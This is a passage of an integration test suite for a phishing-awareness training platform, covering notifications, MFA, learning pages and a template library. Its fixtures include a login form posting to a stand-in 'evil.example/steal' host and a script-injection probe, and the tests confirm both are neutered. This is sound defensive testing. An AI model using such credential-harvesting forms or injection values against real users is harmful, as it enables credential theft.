  await api('/report-button/report', { method: 'POST', body: JSON.stringify({ reportKey: orgAReportKey, reporterEmail: reportEmployee.email, subject: `Suspicious ${stamp}`, senderEmail: `attacker-${stamp}@evil.example`, source: 'OUTLOOK' }) });
  const grouped = (await api('/notifications?limit=50', {}, orgA.accessToken)).body.items.filter((n) => n.type === 'REAL_PHISHING_REPORT' && n.title.includes(`Suspicious ${stamp}`));
  assert(grouped.length === 1 && grouped[0].eventCount === 2 && grouped[0].body === '2 personnes ont signalé ce message.', 'two people reporting the same message make ONE notification with a count, and the same person twice adds nothing');

  // --- an address known to two organisations is attributed to neither: nobody is notified of it ---
  const sharedEmail = `notif-shared-${stamp}@example.com`;
  await api('/employees', { method: 'POST', body: JSON.stringify({ email: sharedEmail, firstName: 'Shared', lastName: 'A' }) }, orgA.accessToken);
  await api('/employees', { method: 'POST', body: JSON.stringify({ email: sharedEmail, firstName: 'Shared', lastName: 'B' }) }, orgB.accessToken);
  await api('/report-button/report', { method: 'POST', body: JSON.stringify({ reportKey: orgAReportKey, reporterEmail: sharedEmail, subject: `Ambiguous ${stamp}`, senderEmail: `attacker-${stamp}@evil.example`, source: 'OUTLOOK' }) });
  assert(JSON.stringify((await api('/notifications?limit=50', {}, orgA.accessToken)).body).includes(`Ambiguous ${stamp}`) && !JSON.stringify((await api('/notifications?limit=50', {}, orgB.accessToken)).body).includes(`Ambiguous ${stamp}`), 'an address that exists in TWO organisations: the key decides — the organisation whose button was used is told, never the other');

  // --- the life cycle of a notification, and who can touch it ---
  assert((await api(`/notifications/${grouped[0].id}/read`, { method: 'POST' }, orgB.accessToken)).status === 404, "another organisation cannot mark a notification read (404, not a false success)");
  assert((await api('/notifications/not-a-uuid/read', { method: 'POST' }, orgA.accessToken)).status === 400 && (await api('/notifications/11111111-1111-4111-8111-111111111111/read', { method: 'POST' }, orgA.accessToken)).status === 404, 'a malformed id is a 400, an unknown one a 404');
  assert((await api('/notifications?page=abc', {}, orgA.accessToken)).status === 400 && (await api('/notifications?limit=999', {}, orgA.accessToken)).status === 400 && (await api('/notifications?filter=nope', {}, orgA.accessToken)).status === 400, 'a malformed list query is a 400, never a database error');
  const readAgain = await api(`/notifications/${grouped[0].id}/read`, { method: 'POST' }, orgA.accessToken);
  assert(readAgain.status < 300 && readAgain.body.readAt !== null, 'marking a notification read succeeds, and the date holds');
  assert((await api(`/notifications/${grouped[0].id}/read`, { method: 'POST' }, orgA.accessToken)).body.readAt === readAgain.body.readAt, 'marking it read twice is harmless');
  assert((await api(`/notifications/${grouped[0].id}/unread`, { method: 'POST' }, orgA.accessToken)).body.readAt === null, 'it can be marked unread again');
  const archived = await api(`/notifications/${grouped[0].id}/archive`, { method: 'POST' }, orgA.accessToken);
  assert(archived.body.archivedAt !== null && !(await api('/notifications?limit=50', {}, orgA.accessToken)).body.items.some((n) => n.id === grouped[0].id) && (await api('/notifications?filter=archived', {}, orgA.accessToken)).body.items.some((n) => n.id === grouped[0].id), 'handled ("traité"): out of the inbox, in the handled list');
  assert((await api(`/notifications/${grouped[0].id}/restore`, { method: 'POST' }, orgA.accessToken)).body.archivedAt === null, 'and it can be put back');

  // --- 3) a MANUAL_APPROVAL program run awaiting approval notifies programs.activate holders ---
  const tomorrow = new Date(Date.now() + 24 * 60 * 60 * 1000).toISOString();
  const { body: program } = await api(
    '/awareness-programs',
    { method: 'POST', body: JSON.stringify({ name: `Notif program ${stamp}`, objective: 'RAISE_AWARENESS', frequency: 'MONTHLY', startAt: tomorrow, audienceType: 'ALL_EMPLOYEES', trainingStrategy: 'NONE', mode: 'MANUAL_APPROVAL' }) },
    orgA.accessToken,
  );
  await api(`/awareness-programs/${program.id}/activate`, { method: 'POST' }, orgA.accessToken);
  const { body: plannedRun } = await api(`/awareness-programs/${program.id}/run-now`, { method: 'POST' }, orgA.accessToken);
  assert(plannedRun.status === 'PLANNED', 'the program run used for the notification test reaches PLANNED');

  const { body: afterProgramList } = await api('/notifications?limit=50', {}, orgA.accessToken);
  const programNotification = afterProgramList.items.find((n) => n.type === 'PROGRAM_APPROVAL_NEEDED' && n.title.includes(program.name));
  assert(Boolean(programNotification), 'a MANUAL_APPROVAL run awaiting approval notifies org A owner (holds programs.activate by default)');
  assert(programNotification.link === `/programs/${program.id}`, 'the approval notification links to the program');

  // --- tenant isolation: none of org A's notifications ever reach org B ---
  const { body: orgBList } = await api('/notifications?limit=50', {}, orgB.accessToken);
  assert(!orgBList.items.some((n) => n.title.includes(campaign.name) || n.title.includes(program.name)), "org B never receives org A's notifications");

  // --- mark-all-read zeroes out the unread counter ---
  const { status: markAllStatus } = await api('/notifications/read-all', { method: 'POST' }, orgA.accessToken);
  assert(markAllStatus === 200 || markAllStatus === 201, 'mark-all-read succeeds');
  const { body: unreadAfterMarkAll } = await api('/notifications/unread-count', {}, orgA.accessToken);
  assert(unreadAfterMarkAll.count === 0, 'unread count is zero after marking everything read');
}

async function testMfa() {
  console.log('\nMFA (TOTP): enrollment, login challenge, backup codes, org enforcement');
  const stamp = Date.now();

  // Fresh, dedicated account+org — never touches orgA/orgB, since enabling MFA changes what their
  // *login* endpoint returns from this point on, which would be a footgun for any later test that
  // ever re-authenticates by password instead of reusing an already-issued token.
  const email = `mfa-${stamp}@example.com`;
  const password = 'Password123!';
  const signup = await api('/auth/signup', { method: 'POST', body: JSON.stringify({ email, password, name: 'MFA Test', organizationName: `MFA Org ${stamp}` }) });
  assert(signup.status === 200 || signup.status === 201, `dedicated account for MFA testing signs up (${signup.status})`);
  const sessionToken = signup.body.accessToken;

  const setup = await api('/auth/mfa/setup', { method: 'POST' }, sessionToken);
  assert((setup.status === 200 || setup.status === 201) && typeof setup.body.secret === 'string' && setup.body.qrCodeDataUrl?.startsWith('data:image/png;base64,'), `mfa/setup returns a secret and a QR code data URL (${setup.status})`);
  const secret = setup.body.secret;

  const wrongEnable = await api('/auth/mfa/enable', { method: 'POST', body: JSON.stringify({ code: '000000' }) }, sessionToken);
  assert(wrongEnable.status === 401, 'mfa/enable rejects a wrong code');

  const correctCode1 = await generateTotpCode({ secret });
  const enable = await api('/auth/mfa/enable', { method: 'POST', body: JSON.stringify({ code: correctCode1 }) }, sessionToken);
  assert((enable.status === 200 || enable.status === 201) && Array.isArray(enable.body.backupCodes) && enable.body.backupCodes.length === 10, `mfa/enable succeeds with the real code and issues 10 backup codes (${enable.status})`);
  const backupCodes = enable.body.backupCodes;

  // login() (not the raw api() helper) from here on: it already backs off and retries on 429 —
  // this test alone makes six /auth/login calls, on top of everything earlier in the suite, and
  // that endpoint is deliberately rate-limited (10/min) as a real anti-bruteforce control.
  const loginAfterEnable = await login(email, password);
  assert(loginAfterEnable.mfaRequired === true && loginAfterEnable.mfaToken, 'login now returns mfaRequired instead of a direct session');
  const mfaToken1 = loginAfterEnable.mfaToken;

  const wrongVerify = await api('/auth/mfa/verify', { method: 'POST', body: JSON.stringify({ mfaToken: mfaToken1, code: '111111' }) });
  assert(wrongVerify.status === 401, 'mfa/verify rejects a wrong code');

  const { status: pendingAsSessionStatus } = await api('/campaigns', {}, mfaToken1);
  assert(pendingAsSessionStatus === 401, 'an mfaPending challenge token is rejected by JwtAuthGuard on a normal protected route, not just accepted as a weaker session');

  const correctCode2 = await generateTotpCode({ secret });
  const verify = await api('/auth/mfa/verify', { method: 'POST', body: JSON.stringify({ mfaToken: mfaToken1, code: correctCode2 }) });
  assert((verify.status === 200 || verify.status === 201) && verify.body.accessToken && verify.body.user?.email === email, 'mfa/verify with the correct code completes login and returns a real session');
  const { status: sessionWorksStatus } = await api('/campaigns', {}, verify.body.accessToken);
  assert(sessionWorksStatus === 200, 'the session returned by mfa/verify actually works on a protected route');

  // --- backup codes: usable once, then dead ---
  const loginForBackup = await login(email, password);
  const backupVerify = await api('/auth/mfa/verify', { method: 'POST', body: JSON.stringify({ mfaToken: loginForBackup.mfaToken, code: backupCodes[0] }) });
  assert((backupVerify.status === 200 || backupVerify.status === 201) && backupVerify.body.accessToken, 'a backup code completes login just like a TOTP code');
  const loginForReuse = await login(email, password);
  const reuseVerify = await api('/auth/mfa/verify', { method: 'POST', body: JSON.stringify({ mfaToken: loginForReuse.mfaToken, code: backupCodes[0] }) });
  assert(reuseVerify.status === 401, 'the same backup code cannot be used a second time');

  // --- disable requires both password and a current code ---
  const correctCode3 = await generateTotpCode({ secret });
  const disable = await api('/auth/mfa/disable', { method: 'POST', body: JSON.stringify({ password, code: correctCode3 }) }, verify.body.accessToken);
  assert(disable.status === 200 || disable.status === 201, 'mfa/disable succeeds with the correct password and a valid code');
  const loginAfterDisable = await login(email, password);
  assert(loginAfterDisable.accessToken && !loginAfterDisable.mfaRequired, 'login returns a direct session again once MFA is disabled');

  // --- organization-enforced MFA: a second, separate account+org ---
  const enforceEmail = `mfa-enforce-${stamp}@example.com`;
  const enforceSignup = await api('/auth/signup', { method: 'POST', body: JSON.stringify({ email: enforceEmail, password, name: 'Enforce Test', organizationName: `Enforce Org ${stamp}` }) });
  const enforceToken = enforceSignup.body.accessToken;
  const { status: requireMfaStatus } = await api('/organizations/me/security-policy', { method: 'PUT', body: JSON.stringify({ requireMfa: true }) }, enforceToken);
  assert(requireMfaStatus === 200 || requireMfaStatus === 201, 'an OWNER can turn on organization-wide MFA enforcement');
  const staleSession = await api('/auth/me', {}, enforceToken);
  assert(staleSession.status === 401 && staleSession.body?.code === 'MFA_SETUP_REQUIRED', 'a session opened BEFORE the policy is refused at once (401 MFA_SETUP_REQUIRED) — not after its 7-day lifetime');

  const loginUnderEnforcement = await login(enforceEmail, password);
  assert(loginUnderEnforcement.mfaSetupRequired === true && loginUnderEnforcement.mfaToken, "a member without personal MFA gets mfaSetupRequired (not mfaRequired) once their org enforces it");
  const setupToken = loginUnderEnforcement.mfaToken;

  // The mfaSetupRequired token — not a real session — can call setup/enable (MfaSetupGuard), but
  // still nothing else, exactly like the mfaRequired challenge token above.
  const { status: setupTokenBlockedStatus } = await api('/campaigns', {}, setupToken);
  assert(setupTokenBlockedStatus === 401, 'the mfaSetupRequired token is likewise rejected on a normal protected route');

  const forcedSetup = await api('/auth/mfa/setup', { method: 'POST' }, setupToken);
  assert((forcedSetup.status === 200 || forcedSetup.status === 201) && forcedSetup.body.secret, 'the mfaSetupRequired token can call mfa/setup — no real session exists yet, but enrollment must still be reachable');
  const forcedCode = await generateTotpCode({ secret: forcedSetup.body.secret });
  const forcedEnable = await api('/auth/mfa/enable', { method: 'POST', body: JSON.stringify({ code: forcedCode }) }, setupToken);
  assert(forcedEnable.status === 200 || forcedEnable.status === 201, 'the mfaSetupRequired token can also call mfa/enable to complete forced enrollment');

  const loginAfterForcedEnroll = await login(enforceEmail, password);
  assert(loginAfterForcedEnroll.mfaRequired === true, 'after forced enrollment, subsequent logins ask for a normal MFA code (mfaRequired), not setup again');
}

async function testTeachableMoment(orgA, orgB) {
  console.log('\nPost-phishing teachable moment: privacy, real content, paths, idempotency, completion, HRM, isolation');
  const stamp = Date.now();
  const SECRET = `Sup3r-Secret-${stamp}!`;
  const waitFor = async (fn, attempts = 30) => {
    for (let i = 0; i < attempts; i += 1) {
      const value = await fn();
      if (value) return value;
      await new Promise((resolve) => setTimeout(resolve, 1000));
    }
    return null;
  };

  const mk = async (label) => (await api('/employees', { method: 'POST', body: JSON.stringify({ email: `learn-${label}-${stamp}@example.com`, firstName: `Learn${label}`, lastName: 'Test' }) }, orgA.accessToken)).body;
  const learner = await mk('a');
  const detector = await mk('b');
  const { body: pageTemplate } = await api(
    '/page-templates',
    { method: 'POST', body: JSON.stringify({ name: `Learning landing ${stamp}`, category: 'Général', contentType: 'HTML', body: '<h1>Connexion</h1><form action="https://evil.example/steal"><input name="email" type="text"/><input name="password" type="password" autocomplete="on"/><textarea name="note"></textarea><button>Go</button></form>' }) },
    orgA.accessToken,
  );
  const { body: scenarios } = await api('/scenarios', {}, orgA.accessToken);
  const m365 = scenarios.find((s) => s.category === 'Microsoft 365') ?? scenarios[0];
  const { body: campaign } = await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `Learning ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId: m365.id, landingPageTemplateId: pageTemplate.id, employeeIds: [learner.id, detector.id] }) }, orgA.accessToken);
  const { body: launch } = await api(`/campaigns/${campaign.id}/launch`, { method: 'POST' }, orgA.accessToken);
  // Tokens are matched to people through the recipient list, never through array order.
  const { body: roster } = await api(`/campaigns/${campaign.id}/report/recipients`, {}, orgA.accessToken);
  const urlFor = (employeeId) => launch._devTrackingUrls.find((u) => u.recipientId === roster.items.find((r) => r.employeeId === employeeId)?.recipientId).trackingUrl;
  const urls = [urlFor(learner.id), urlFor(detector.id)];
  const learnerToken = urls[0].split('/t/')[1];
  const detectorToken = urls[1].split('/t/')[1];
  const sent = await waitFor(async () => (await api(`/campaigns/${campaign.id}/report`, {}, orgA.accessToken)).body.kpis.sent >= 2);
  assert(Boolean(sent), 'learning test campaign is sent');

  // --- the simulated login page can never transmit what the person types ---
  await fetch(urls[0], { redirect: 'manual' });
  const landingHtml = await (await fetch(`${PUBLIC_URL}/p/${learnerToken}`)).text();
  assert(!/<(input|textarea|select)\b[^>]*\sname\s*=/i.test(landingHtml), 'the simulated login page has NO named form control (an unnamed field is never serialised by the browser)');
  assert(!landingHtml.includes('evil.example') && landingHtml.includes(`/p/${learnerToken}/submit`), 'the form action is forced to our neutered endpoint');
  assert(/<input[^>]*type="password"[^>]*autocomplete="off"|<input[^>]*autocomplete="off"[^>]*type="password"/i.test(landingHtml), 'autofill is disabled on the password field');
  const submit = await fetch(`${PUBLIC_URL}/p/${learnerToken}/submit`, { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: `password=${encodeURIComponent(SECRET)}`, redirect: 'manual' });
  assert(submit.status === 303, `the neutered form POST answers 303 See Other (got ${submit.status})`);
  assert(!(submit.headers.get('location') ?? '').includes(SECRET), 'the typed value never appears in the redirect');

  const landingCsp = (await fetch(`${PUBLIC_URL}/p/${learnerToken}`)).headers.get('content-security-policy') ?? '';
  assert(/form-action [^;]*:3000/.test(landingCsp) && !/upgrade-insecure-requests/.test(landingCsp) && !/script-src/.test(landingCsp.replace("default-src 'none'", '')), 'the landing page CSP lets the form reach the API and the learning page, upgrades nothing, and still allows no script');

  // --- a pasted design with NO <form> and a type="button" primary button must still submit, and be recorded as compromised credentials ---
  const bare = await mk('c');
  const { body: bareTpl } = await api('/page-templates', { method: 'POST', body: JSON.stringify({ name: `Bare login ${stamp}`, category: 'Général', contentType: 'HTML', body: '<div class="card" style="padding:8px"><input type="text" placeholder="Email"><input type="password" placeholder="Mot de passe"><a href="#">Aide</a><button type="button" style="color:#fff">Suivant</button><button type="button" class="lang">Français</button></div>' }) }, orgA.accessToken);
  const { body: bareCampaign } = await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `Bare ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId: m365.id, landingPageTemplateId: bareTpl.id, employeeIds: [bare.id] }) }, orgA.accessToken);
  const { body: bareLaunch } = await api(`/campaigns/${bareCampaign.id}/launch`, { method: 'POST' }, orgA.accessToken);
  const bareToken = bareLaunch._devTrackingUrls[0].trackingUrl.split('/t/')[1];
  const bareHtml = await (await fetch(`${PUBLIC_URL}/p/${bareToken}`)).text();
  assert(/<form[^>]*display:contents/.test(bareHtml) && /<button[^>]*type="submit"[^>]*>Suivant/.test(bareHtml) && /<button type="button" class="lang"/.test(bareHtml), 'a form-less design is made submittable without changing its layout (display:contents form, only the primary button becomes submit)');
  assert(bareHtml.includes('class="card" style="padding:8px"') && !/<input[^>]*\sname=/.test(bareHtml), 'the original markup and styles are untouched and no field is named');
  const bareSubmit = await fetch(`${PUBLIC_URL}/p/${bareToken}/submit`, { method: 'POST', redirect: 'manual' });
  assert(bareSubmit.status === 303 && (bareSubmit.headers.get('location') ?? '').includes(`/s/${bareToken}`), 'submitting redirects to the post-phishing page');
  const { body: bareReport } = await api(`/campaigns/${bareCampaign.id}/report`, {}, orgA.accessToken);
  assert(bareReport.funnel.find((f) => f.key === 'submitted').unique === 1 && bareReport.funnel.find((f) => f.key === 'submitted').label === 'Identifiants compromis', 'the report records the credentials as compromised');
  assert((await api(`/public/learning/${bareToken}`)).body.moment.path === 'CREDENTIAL', 'the learning page follows the CREDENTIAL path');

  // --- the other person reports the message (without clicking it: that is what a detection is) ---
  await api(`/public/simulation/${detectorToken}/report`, { method: 'POST' });

  // --- CREDENTIAL path, built from the real scenario ---
  const { status, body: view } = await api(`/public/learning/${learnerToken}?lang=fr`);
  assert(status === 200 && view.moment, 'the learning experience is served for a valid token');
  const m = view.moment;
  assert(m.path === 'CREDENTIAL', `a person who submitted the form follows the CREDENTIAL path (got ${m.path})`);
  assert(/^PHISHING_[A-Z0-9]+_V\d+$/.test(m.contentVersion), `content is versioned (${m.contentVersion})`);
  assert(m.scenario.subject === m365.subject && m.scenario.senderEmail === m365.senderEmail, 'the replayed message is the real scenario (subject and sender come from the data)');
  assert(m.redFlags.length >= 2 && m.redFlags.every((f) => f.label && (f.source === 'AUTHOR' || f.explanation)), 'every analysed red flag carries an explanation (author notes are kept verbatim)');
  assert(m.redFlags.filter((f) => f.source === 'ANALYSIS' && f.evidence).every((f) => `${m.scenario.subject} ${m.scenario.senderName} ${m.scenario.senderEmail} ${JSON.stringify(m.scenario.body)}`.toLowerCase().includes(f.evidence.toLowerCase())), 'every evidence cited is really present in the message (nothing invented)');
  assert(m.quiz.length >= 2 && m.quiz.every((q) => Object.keys(q).sort().join() === 'id,kind,options,stem'), 'the public quiz exposes no answer key');
  assert(!JSON.stringify(view).includes(SECRET) && !JSON.stringify(view).toLowerCase().includes('correctindex'), 'no typed value and no answer key anywhere in the response');
  assert(!JSON.stringify(view).includes(learner.email) && !JSON.stringify(view).includes(learner.id), 'no e-mail or internal employee id in the response');
  assert(m.actions.reporting.contact === null, 'no reporting address is invented when the organisation configured none');

  // --- reloads are idempotent: still one session ---
  await api(`/public/learning/${learnerToken}?lang=fr`);
  await api(`/public/learning/${learnerToken}?lang=en`);
  const { body: enView } = await api(`/public/learning/${learnerToken}?lang=en`);
  assert(enView.moment.locale === 'en' && enView.moment.scenario.subject === m365.subject, 'the experience is available in English without altering the scenario data');
  await api(`/public/learning/${learnerToken}?lang=fr`);
  const afterReload = (await api(`/campaigns/${campaign.id}/report/learning`, {}, orgA.accessToken)).body;
  assert(afterReload.opened === 0, `loading the page creates no session: a scanner running its JavaScript is not a reader (opened=${afterReload.opened})`);
  assert(afterReload.reached === 1, `"reached" counts the person who clicked, not the one who only reported from their mailbox (reached=${afterReload.reached})`);

  // --- events: whitelisted, validated, idempotent; nothing free-form is accepted ---
  const ev = (body) => api(`/public/learning/${learnerToken}/events`, { method: 'POST', body: JSON.stringify(body) });
  assert((await ev({ type: 'TEACHABLE_MOMENT_STARTED' })).status === 200, 'STARTED accepted');
  await ev({ type: 'TEACHABLE_MOMENT_STARTED' });
  assert((await api(`/campaigns/${campaign.id}/report/learning`, {}, orgA.accessToken)).body.opened === 1, 'the session exists from "Commencer", once, however many times the event is sent');
  assert((await ev({ type: 'LEARNING_COMPLETED' })).status === 400, 'a browser cannot declare the learning completed');
  assert((await ev({ type: 'RED_FLAG_EXPLORED', flagId: 'nope' })).status === 400, 'an unknown flag id is rejected');
  assert((await ev({ type: 'RED_FLAG_EXPLORED', flagId: m.redFlags[0].id, password: SECRET })).status === 400, 'extra fields (e.g. a typed value) are rejected, never stored');
  const first = await ev({ type: 'RED_FLAG_EXPLORED', flagId: m.redFlags[0].id });
  const again = await ev({ type: 'RED_FLAG_EXPLORED', flagId: m.redFlags[0].id });
  assert(first.body.recorded === true && again.body.recorded === false, 'the same event twice is recorded once (idempotent)');
  assert((await api(`/public/learning/${learnerToken}/complete`, { method: 'POST' })).body.completed === false, 'completion is refused while the quiz and required flags are not done ("page loaded" ≠ "learned")');
  await ev({ type: 'RED_FLAG_EXPLORED', flagId: m.redFlags[1].id });

  // --- quiz graded server-side ---
  const answer = (questionId, answers) => api(`/public/learning/${learnerToken}/quiz/answer`, { method: 'POST', body: JSON.stringify({ questionId, answers }) });
  assert((await answer(m.quiz[0].id, [99])).status === 400, 'out-of-range quiz answer rejected');
  let last;
  for (const q of m.quiz) {
    const r = await answer(q.id, [0]);
    assert(r.status === 200 && typeof r.body.correct === 'boolean' && Array.isArray(r.body.correctAnswers) && r.body.explanation, `quiz "${q.id}" gives immediate feedback with an explanation`);
    last = r.body;
  }
  const replay = await answer(m.quiz[0].id, [1]);
  assert(replay.body.alreadyAnswered === true, 'answering the same question again does not change the recorded result');
  assert(last.quizCompleted === true && last.completed === true, 'finishing the quiz after exploring the flags completes the learning');
  const done = await api(`/public/learning/${learnerToken}/complete`, { method: 'POST' });
  assert(done.body.completed === true && done.body.alreadyCompleted === true, 'completing again is a no-op (completion recorded once)');
  const resumed = (await api(`/public/learning/${learnerToken}`)).body;
  assert(resumed.progress.completed === true && resumed.progress.flagsExplored.length >= 2, 'a returning visitor sees the completed state');

  // --- DETECTED path (positive reinforcement) ---
  const { body: detectedView } = await api(`/public/learning/${detectorToken}`);
  assert(detectedView.moment.path === 'DETECTED', `a person who reported follows the DETECTED path (got ${detectedView.moment.path})`);

  // --- invalid / cross-tenant / unauthenticated ---
  const bad = await api('/public/learning/not-a-real-token-at-all');
  assert(bad.status === 410 && bad.body.code === 'INVALID', 'an unknown token gets 410 INVALID');
  assert((await api('/public/learning/x')).status === 410, 'a malformed token gets 410, not a 500');
  assert((await api(`/campaigns/${campaign.id}/report/learning`, {}, orgB.accessToken)).status === 404, "org B cannot read org A's learning report");
  assert((await api(`/campaigns/${campaign.id}/report/learning`)).status === 401, 'the learning report requires authentication');

  // --- legacy public view no longer leaks the answer key ---
  const legacy = await api(`/public/simulation/${learnerToken}`);
  assert(!JSON.stringify(legacy.body).includes('correctIndex'), 'the legacy simulation view no longer exposes correct answers');

  // --- reports & KPIs ---
  const report = (await api(`/campaigns/${campaign.id}/report/learning`, {}, orgA.accessToken)).body;
  assert(report.completed === 1 && report.reached >= 1 && report.byPath.some((p) => p.path === 'CREDENTIAL'), `the campaign learning report counts one completion (completed=${report.completed}, reached=${report.reached})`);
  assert(report.completionRate !== null && report.quizCorrectRate !== null, 'completion and quiz-success KPIs are computed');
  assert(!JSON.stringify(report).includes(learner.email), 'the learning report holds no personal identifiers');
  assert(report.opened === 1 && report.reached === 1, `the detector, who only loaded the page, is neither opened nor reached (opened=${report.opened}, reached=${report.reached})`);

  // --- a report made after the learning page detects nothing, whatever the route ---
  const beforeLate = (await api(`/campaigns/${campaign.id}/report`, {}, orgA.accessToken)).body;
  const lateReport = await api(`/public/simulation/${learnerToken}/report`, { method: 'POST' });
  const afterLate = (await api(`/campaigns/${campaign.id}/report`, {}, orgA.accessToken)).body;
  assert(lateReport.body.reported === false, 'a report made after starting the learning page is answered as not counted');
  assert(afterLate.kpis.reportRate === beforeLate.kpis.reportRate && afterLate.kpis.awarenessScore === beforeLate.kpis.awarenessScore, 'it changes neither the report rate nor the score');
  assert(afterLate.excludedInteractions.afterReveal === 1, 'and the report says it was set aside, and why');
  const overview = (await api('/risk/overview?period=7d', {}, orgA.accessToken)).body;
  assert(overview.learning && overview.learning.completed >= 1, 'the risk overview carries a separate learning block');

  // --- HRM: a completed learning moment becomes a TEACHABLE_MOMENT intervention, without touching the score model ---
  let recalc = await api('/risk/recalculate', { method: 'POST' }, orgA.accessToken);
  if (recalc.status === 429) {
    await new Promise((resolve) => setTimeout(resolve, 61_000));
    recalc = await api('/risk/recalculate', { method: 'POST' }, orgA.accessToken);
  }
  // Read on the person's risk profile (GET /risk/interventions was removed on 2026-12-10: no screen used it).
  const intervention = await waitFor(async () => {
    const { body } = await api(`/risk/employees/${learner.id}`, {}, orgA.accessToken);
    return body.interventions?.find((i) => i.type === 'TEACHABLE_MOMENT') ?? null;
  }, 45);
  assert(Boolean(intervention) && intervention.status === 'COMPLETED', 'the completed learning moment is mirrored as a COMPLETED TEACHABLE_MOMENT intervention');
  const profile = (await api(`/risk/employees/${learner.id}`, {}, orgA.accessToken)).body;
  assert(!JSON.stringify(profile).includes(SECRET), 'the risk profile never contains a typed value');

  // --- admin preview (read-only, with a content validation report) ---
  const preview = await api(`/scenarios/${m365.id}/learning-preview?lang=fr&path=CLICKED&landingPage=1`, {}, orgA.accessToken);
  assert(preview.status === 200 && preview.body.preview === true && preview.body.validation.ok === true, 'admin preview renders the scenario and reports valid content');
  assert(Array.isArray(preview.body.answerKey), 'the admin preview includes the answer key for review');
  assert((await api('/scenarios/not-a-uuid/learning-preview', {}, orgA.accessToken)).status === 400, 'the preview rejects a malformed id');
  assert((await api(`/scenarios/${m365.id}/learning-preview`)).status === 401, 'the preview requires authentication');

  // --- organisation settings: accessibility guard, sanitisation, reflected in the experience ---
  assert((await api('/settings/learning', { method: 'PUT', body: JSON.stringify({ primaryColor: '#ffff00' }) }, orgA.accessToken)).status === 400, 'a low-contrast brand colour is refused');
  assert((await api('/settings/learning', { method: 'PUT', body: JSON.stringify({ reportingMethod: 'HACK' }) }, orgA.accessToken)).status === 400, 'an unknown reporting method is refused');
  const saved = await api('/settings/learning', { method: 'PUT', body: JSON.stringify({ reportingMethod: 'FORWARD', securityTeamContact: 'security@acme.example <script>alert(1)</script>', primaryColor: '#4f46e5' }) }, orgA.accessToken);
  assert(saved.status === 200 && !JSON.stringify(saved.body).includes('<'), 'settings are sanitised (no markup kept)');
  const branded = (await api(`/public/learning/${detectorToken}`)).body.moment;
  assert(branded.actions.reporting.method === 'FORWARD' && String(branded.actions.reporting.contact).startsWith('security@acme.example'), 'the organisation-configured reporting channel is what the person is shown');
  assert(branded.brand.primaryColor === '#4f46e5', 'the organisation accent colour is applied');
  const orgBView = (await api('/settings/learning', {}, orgB.accessToken)).body;
  assert(!orgBView.securityTeamContact, "org A's settings never leak to org B");
  assert((await api('/settings/learning', { method: 'PUT', body: JSON.stringify({}) }, orgA.accessToken)).status === 200, 'settings can be reset');

  // --- expiry: a link older than the TTL says so (distinct from invalid) is covered by the pure spec; here we only check the code shape ---
  assert(bad.body.message && !/token|hash/i.test(bad.body.message), 'error messages reveal nothing about tokens');
}

async function testTemplateLibrary(orgA, orgB) {
  console.log('\nHumely template library: catalogue, previews, landing safety, multi-tenant, "Use template" → campaign → learning → report');
  const stamp = Date.now();
  const SECRET = `Lib-Secret-${stamp}!`;
  const waitFor = async (fn, attempts = 30) => {
    for (let i = 0; i < attempts; i += 1) {
      const value = await fn();
      if (value) return value;
      await new Promise((resolve) => setTimeout(resolve, 1000));
    }
    return null;
  };

  // --- catalogue ---
  // The library now also lists admin-authored templates published through /admin/scenarios (not
  // just the 10 curated, seeded ones below) — so only the curated set is held to the "full
  // metadata" bar; the broader checks (count, no dupes, no answer-key leak, same list for every
  // tenant) apply to the whole catalogue, curated or not.
  const SEEDED_SLUGS = new Set([
    'document-partage-collaboratif', 'reunion-visio-invitation', 'cloud-session-a-valider', 'signature-electronique-avenant',
    'crm-notification-opportunite', 'dossier-partage-stockage-cloud', 'rh-document-disponible', 'facture-fournisseur-portail',
    'it-verification-acces', 'colis-livraison-frais',
  ]);
  const { status, body: cards } = await api('/library/templates', {}, orgA.accessToken);
  assert(status === 200 && Array.isArray(cards) && cards.length >= 10, `the library lists at least the 10 published platform templates (got ${cards?.length})`);
  assert(new Set(cards.map((c) => c.slug)).size === cards.length, 'no duplicated template');
  const seededCards = cards.filter((c) => SEEDED_SLUGS.has(c.slug));
  assert(seededCards.length === 10, `all 10 seeded templates are present (got ${seededCards.length})`);
  for (const d of ['EASY', 'MEDIUM', 'HARD', 'EXPERT']) assert(seededCards.some((c) => c.difficulty === d), `difficulty ${d} is represented among the seeded templates`);
  assert(new Set(seededCards.map((c) => c.libraryCategory)).size >= 6, 'at least six library categories are used among the seeded templates');
  assert(seededCards.every((c) => c.redFlagCount >= 3 && c.redFlagCount <= 6 && c.estimatedMinutes > 0 && c.objective && c.landingPageTemplateId), 'every seeded card carries duration, objective, 3–6 red flags and its landing page');
  assert(!/teachable|explanationCorrect|correct"/.test(JSON.stringify(cards)), 'the library list never carries the quiz answer key or clue text');
  assert((await api('/library/templates')).status === 401, 'the library requires authentication');
  const otherTenant = (await api('/library/templates', {}, orgB.accessToken)).body;
  assert(otherTenant.length === cards.length, 'every tenant sees the same platform catalogue');

  const { body: scenarioList } = await api('/scenarios', {}, orgA.accessToken);
  const libRows = scenarioList.filter((s) => s.slug);
  assert(libRows.length >= 10 && !/teachable|explanationCorrect|emailText/.test(JSON.stringify(libRows)), 'the existing scenario list exposes library metadata but not the answer key');

  // --- previews of all ten templates ---
  let landingsOk = 0;
  for (const card of seededCards) {
    const { status: ps, body: pv } = await api(`/library/templates/${card.id}/preview`, {}, orgA.accessToken);
    const email = pv?.email; const landing = pv?.landing;
    const ok = ps === 200 && email?.html && !/<script|javascript:|\{\{link\}\}/i.test(email.html) && /<table/.test(email.html) && email.text && email.senderAddress.endsWith('.humely-simulation.example') && email.preheader
      && landing?.html && /hx-page/.test(landing.html) && /<style>/.test(landing.html) && /<form[^>]*action="#"/.test(landing.html) && /type="password"/.test(landing.html)
      && !/<input[^>]*\sname=/i.test(landing.html) && !/<script|https?:\/\/(?!www\.w3\.org)/i.test(landing.html.replace(/<style>[\s\S]*?<\/style>/, ''));
    if (ok) landingsOk += 1; else console.error('   preview problem for', card.slug, ps);
  }
  assert(landingsOk === 10, `all ten previews render a safe e-mail and an inert, responsive landing page without any named form field (${landingsOk}/10)`);
  const designs = new Set();
